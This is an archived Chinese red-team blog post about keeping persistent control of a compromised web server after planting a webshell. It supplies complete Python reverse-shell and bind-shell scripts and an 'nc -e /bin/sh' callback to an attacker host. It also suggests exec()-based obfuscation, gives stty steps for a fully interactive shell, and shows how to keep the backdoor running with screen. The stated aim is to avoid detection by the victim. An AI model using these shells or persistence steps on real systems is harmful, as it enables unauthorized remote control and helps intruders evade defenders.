---
title: 持久化控制手段
author: Tr0y
blog_name: Tr0y's Blog
blog_url: https://www.tr0y.wang/
source_url: https://www.tr0y.wang/2018/06/02/Ctrl4ever
published_at: '2018-06-02'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Tr0y
- Hexo
- Blog
- 博客
- 信息安全
- 工具
- Python
summary: 搞定一个站之后经常要做持久化, 防止 webshell 被发现之后的尴尬局面, 或者是主动删除 webshell, 降低被发现的概率.
license: 版权归原作者所有
content_hash: sha256:1b53546d5d4d0ab51c25ad036f5d7e28bcb784fd928f18f51e9761eca00cf699
---

> **原文标题**：持久化控制手段
> **作者 / 博客**：Tr0y（[Tr0y's Blog](https://www.tr0y.wang/)）
> **原文链接**：<https://www.tr0y.wang/2018/06/02/Ctrl4ever>
> **发布日期**：2018-06-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

搞定一个站之后经常要做持久化, 防止 webshell 被发现之后的尴尬局面, 或者是主动删除 webshell, 降低被发现的概率.

## target <=> self

这种情况我们最喜欢了。畅通无阻

## target <=x self

> target 监听，self 请求

target 监听:

- python: `python shell_forward.py self_port`

self 请求:

- nc: `nc target_ip target_port`

## target x=> self

不是所有服务器都可以被直接访问的, 这时候就需要反弹 shell
> target 请求，self 监听

target 请求:

- nc: `nc -e /bin/sh self_ip self_port`
- python: `python reverse_shell.py self_ip self_port`

self 监听:

- nc: `nc -l self_port` / `nc -l -p self_port`

## target x=x self

需要借助其他手段穿透 target 的内网。实际上最方便的就是放在公网的服务器上来接收反弹的 shell

## code

**reverse_shell.py**

```nim
# -*- coding:utf-8 -*-

import socket
import subprocess
import sys

def shell(ip, port):
    s = socket.socket()
    s.connect((ip, port))
    s.sendall(b"> ")
    while 1:
        recv = s.recv(1024)
        if recv == b"exit\n" or not recv:
            break
        try:
            proc = subprocess.Popen(recv, shell=True, stdout=subprocess.PIPE,
                                    stderr=subprocess.PIPE, stdin=subprocess.PIPE)
        except:
            break
        s.sendall(proc.stdout.read()+proc.stderr.read()+b"\n> ")

while 1:
    try:
        shell(sys.argv[1], int(sys.argv[2]))
    except:
        continue
```

或

```css
# -*- coding:utf-8 -*-
import os
import socket
import pty  #or subprocess
import sys

def shell():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((sys.argv[1], int(sys.argv[2])))
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
    os.unsetenv("HISTFILE")
    os.unsetenv("HISTFILESIZE")
    pty.spawn("/bin/sh")  # or subprocess.call(["/bin/sh","-i"])
    s.close()

while 1:
    try:
        shell()
    except:
        pass
```

**shell_forward.py**

```routeros
# -*- coding:utf-8 -*-
from socket import *
import subprocess
import sys
server = socket(AF_INET, SOCK_STREAM)
server.bind(('0.0.0.0', int(sys.argv[1])))
server.listen(5)
#print 'waiting for connect'
while 1:
    talk, addr = server.accept()
    #print 'connect from', addr
    proc = subprocess.Popen(["python -c 'import pty; pty.spawn(\"/bin/sh\")'"],
                            stdin=talk,
                            stdout=talk,
                            stderr=talk,
                            shell=True)
```

**以上的代码均可使用 exec("...") 压缩然后进行各种各样的混淆/编码/加密**
exec 使用方法如下：

```stylus
exec("print('shell')")
```

## 交互性

以上制造出来的 shell 功能受限, 如不小心按下 `Ctrl+c` 会退出, 箭头键无法使用, 无历史记录, tab 补全等等, 解决方法如下:

1. 按上面的方法搞一个普通的 shell 出来
2. Ctrl+z 把这个 shell 挂到后台执行
3. 运行 `stty raw -echo;fg;reset;reset`

运行后是这样的:

![p1](./images/01.webp)

p1

其实已经好了, 随便输入命令即可:

![p2](./images/02.png)

p2

此时的 shell 已经很完善了, 交互性很强

## shell 后台持续连接

假如是反弹 shell, 反弹到你的服务器上去, 而你的服务器是用 ssh shell 连接到, 那么退出 ssh 后后门 shell 也跟着停止了. 可以使用 `screen` 实现后台持续:

1. `screen -S shell` 创建一个名为 `shell` 的 `session`, 它会自动把当前这个 shell 弄成一个后台运行的 shell session, 所有在这个 shell 里运行的程序会一直保持持续状态, 即使你退出 ssh.
2. 按上面的步骤搞一个交互式的 shell
3. 退出 ssh(直接关闭终端), 去睡觉
4. 想继续使用后门 shell 的时候, 只需要重新登录 ssh, 然后用 `screen -lst` 查看所有的 session, `screen -r shell` 恢复叫 `shell` 的这个 session.

经过测试, `nohup` + `&` 是不行的, 关了 ssh 后进程是存在, 但是没法恢复。不知道有没有其他办法, 总之 `screen` 是比较好的了。

## 隐藏 webshell

[放链接](https://www.tr0y.wang/2018/06/11/HideWebShell/)

## msf 的相关控制手段

待更新

## 利用 .user.ini 制造 PHP 后门

[传送门🚪](https://www.tr0y.wang/2018/06/11/.user.ini的PHP后门-乌云知识库/)

## 后记

后面遇到更好的思路会再增加

来呀快活呀

![](./images/03.webp)
